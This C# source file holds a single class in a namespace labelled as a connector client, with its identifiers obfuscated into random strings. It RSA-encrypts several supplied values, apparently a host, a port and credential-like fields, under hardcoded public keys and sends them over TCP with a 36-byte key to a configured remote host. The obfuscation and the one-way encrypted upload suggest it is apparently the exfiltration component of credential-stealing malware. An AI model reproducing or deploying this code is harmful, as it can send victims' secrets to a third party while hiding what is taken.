using System;
using System.Net.Sockets;
using System.Security.Cryptography;
using System.Text;

namespace Sam.Connectors.Clients;

public class KZ2mFMLm50Vv9lgUGtJI9QWtWHW7jW7YcpLi
{
	private readonly string BE5Yhp4fCJdXi82vgZ29zjvaVddcQJDxrP77;

	private readonly int AURoudoff8fMFylZjFjwxQ9hOeXGpxqTaKc0;

	private readonly string ryso3saE9wtTH6BNqfJcU7fbmHhwhT3mALBH;

	public KZ2mFMLm50Vv9lgUGtJI9QWtWHW7jW7YcpLi(string BE5Yhp4fCJdXi82vgZ29zjvaVddcQJDxrP77, int AURoudoff8fMFylZjFjwxQ9hOeXGpxqTaKc0, string ryso3saE9wtTH6BNqfJcU7fbmHhwhT3mALBH)
	{
		this.BE5Yhp4fCJdXi82vgZ29zjvaVddcQJDxrP77 = BE5Yhp4fCJdXi82vgZ29zjvaVddcQJDxrP77;
		this.AURoudoff8fMFylZjFjwxQ9hOeXGpxqTaKc0 = AURoudoff8fMFylZjFjwxQ9hOeXGpxqTaKc0;
		this.ryso3saE9wtTH6BNqfJcU7fbmHhwhT3mALBH = ryso3saE9wtTH6BNqfJcU7fbmHhwhT3mALBH;
	}

	public void fun112(string g2L0iMDCNkTqVdolGWzGfKuygGMsov7JHKqe, int CRtlPMLaaS69CNDvbSFOEUWZeVBdBJlPYB1, string SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9, string JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV, string j7Bm6pEHDUh0NiApqt2iSa1rFwmHF5s1PJ8V, TcpClient FXBgZXuQ9ThsPoBipwaps5OsjDcdZOBsxsfW)
	{
		FXBgZXuQ9ThsPoBipwaps5OsjDcdZOBsxsfW.Connect(BE5Yhp4fCJdXi82vgZ29zjvaVddcQJDxrP77, AURoudoff8fMFylZjFjwxQ9hOeXGpxqTaKc0);
		using NetworkStream stream = FXBgZXuQ9ThsPoBipwaps5OsjDcdZOBsxsfW.GetStream();
		fun114(g2L0iMDCNkTqVdolGWzGfKuygGMsov7JHKqe, CRtlPMLaaS69CNDvbSFOEUWZeVBdBJlPYB1, SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9, JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV, j7Bm6pEHDUh0NiApqt2iSa1rFwmHF5s1PJ8V, stream);
	}

	public void EQIldi7KPMHlqxxdHh3Lwz6cc4Xuw5H4eEzG(string g2L0iMDCNkTqVdolGWzGfKuygGMsov7JHKqe, int CRtlPMLaaS69CNDvbSFOEUWZeVBdBJlPYB1, string SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9, string JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV, string uKr1zHmVOMi55o4OVvBTb8RRWo4XB3P7yBkr)
	{
		string xmlString = "<RSAKeyValue><Modulus>uG5cHTiqqJlt/xfhI92aiCYBAn42vrGbLZRnFwcQ/0Ds8ZSXQ3v+EGd5DI+6XYOoqIfP+4k390dtrhw6tTEAISFdC+8yy6G9hW08K4SFEKKdpVziP6TnO96aWB4d4YNYb/77dfF8R8x7RX59AuEqEPQ+pQnUWOJKTnLhAv3td5npjjHf0tMFja/apuuIdcC1zCUTfzf7XRLNateeTqo7wwYQ6FTp8ffOCrWhmyBKMaN7mwylBVOCIxA3AP09T5fI2HDyh0FYJ31NgU3LqdYJSBOey66S7iL4GymnpUmC+Y585S1xj9yxzVKMSsLxTXxsc1CCUN+N17CtfUc43BNS9Q==</Modulus><Exponent>AQAB</Exponent></RSAKeyValue>";
		try
		{
			string s = ((SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9.Length >= 244) ? SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9.Substring(0, 244) : SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9);
			using RSA rSA = RSA.Create();
			rSA.FromXmlString(xmlString);
			rSA.ExportParameters(includePrivateParameters: false);
			byte[] bytes = Encoding.UTF8.GetBytes(s);
			SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9 = Convert.ToBase64String(rSA.Encrypt(bytes, RSAEncryptionPadding.Pkcs1));
		}
		catch
		{
			SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9 = "";
		}
		int num = 244;
		try
		{
			string text = JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV;
			string s2 = ((text.Length >= 244) ? text.Substring(0, 244) : text);
			using RSA rSA2 = RSA.Create();
			rSA2.FromXmlString(xmlString);
			rSA2.ExportParameters(includePrivateParameters: false);
			byte[] bytes2 = Encoding.UTF8.GetBytes(s2);
			JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV = Convert.ToBase64String(rSA2.Encrypt(bytes2, RSAEncryptionPadding.Pkcs1));
		}
		catch
		{
			JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV = "";
		}
		string text2 = uKr1zHmVOMi55o4OVvBTb8RRWo4XB3P7yBkr;
		try
		{
			string text3 = ((text2.Length >= num) ? text2.Substring(text2.Length - num, num) : text2);
			_ = text3.Length;
			using RSA rSA3 = RSA.Create();
			rSA3.FromXmlString(xmlString);
			rSA3.ExportParameters(includePrivateParameters: false);
			byte[] bytes3 = Encoding.UTF8.GetBytes(text3);
			text2 = Convert.ToBase64String(rSA3.Encrypt(bytes3, RSAEncryptionPadding.Pkcs1));
		}
		catch
		{
			text2 = "";
		}
		using TcpClient fXBgZXuQ9ThsPoBipwaps5OsjDcdZOBsxsfW = new TcpClient();
		fun112(g2L0iMDCNkTqVdolGWzGfKuygGMsov7JHKqe, CRtlPMLaaS69CNDvbSFOEUWZeVBdBJlPYB1, SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9, JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV, text2, fXBgZXuQ9ThsPoBipwaps5OsjDcdZOBsxsfW);
	}

	public string J90vFrE49oz5gXiQT6kRSFzntrOrExV1YvQS(string text)
	{
		string xmlString = "<RSAKeyValue><Modulus>n530yttF2scmWCa0GsAL0n1eruKryeFrcFGZO6RpGV9uAOaAAbBv+Qs8kaBYIGpdvicGTPZRacxlJFm0EOvNrE3WxXtuMac54MLcTiItygZoXoetb4mhR8dZo6YvCy6y7STkt2+yPRU6DOCTNbM5sF+XIkvLHhMwrwI/+LfD7XA0dM80CEzPNUOxdZtKe8zeChg5yy687M02LPUDNgtOZWuQatn1oaUqOjZsiSr0HorfiiBZC66FVfto42xjaHqx8acUAaLcGhPKzz54l2GIv2MRRa4+NXqZ4l0F1t1J5NGiXl6ZVXYq7gW1S6xjAxk//OYpfp+qKAknNQpNDNl9nQ==</Modulus><Exponent>AQAB</Exponent></RSAKeyValue>";
		using RSA rSA = RSA.Create();
		rSA.FromXmlString(xmlString);
		rSA.ExportParameters(includePrivateParameters: false);
		byte[] bytes = Encoding.UTF8.GetBytes(text);
		text = Convert.ToBase64String(rSA.Encrypt(bytes, RSAEncryptionPadding.Pkcs1));
		return text;
	}

	public void fun114(string g2L0iMDCNkTqVdolGWzGfKuygGMsov7JHKqe, int CRtlPMLaaS69CNDvbSFOEUWZeVBdBJlPYB1, string SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9, string JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV, string input, NetworkStream stream)
	{
		byte[] bytes = Encoding.UTF8.GetBytes(ryso3saE9wtTH6BNqfJcU7fbmHhwhT3mALBH);
		if (bytes.Length != 36)
		{
			throw new ArgumentException("Key must be exactly 36 bytes in UTF-8 encoding");
		}
		stream.Write(bytes, 0, bytes.Length);
		byte[] bytes2 = Encoding.UTF8.GetBytes(J90vFrE49oz5gXiQT6kRSFzntrOrExV1YvQS(g2L0iMDCNkTqVdolGWzGfKuygGMsov7JHKqe.ToString()) + "\n" + J90vFrE49oz5gXiQT6kRSFzntrOrExV1YvQS(CRtlPMLaaS69CNDvbSFOEUWZeVBdBJlPYB1.ToString()) + "\n" + SmIa6zTmlkrPppF4vhruliLBlvs8J8MtCAJ9 + "\n" + JvdVWd8pRqDFRfz13oXWRF3ylaLgs40oScV + "\n" + input);
		stream.Write(bytes2, 0, bytes2.Length);
		byte[] array = new byte[1024];
		int count = stream.Read(array, 0, array.Length);
		Encoding.UTF8.GetString(array, 0, count);
	}
}
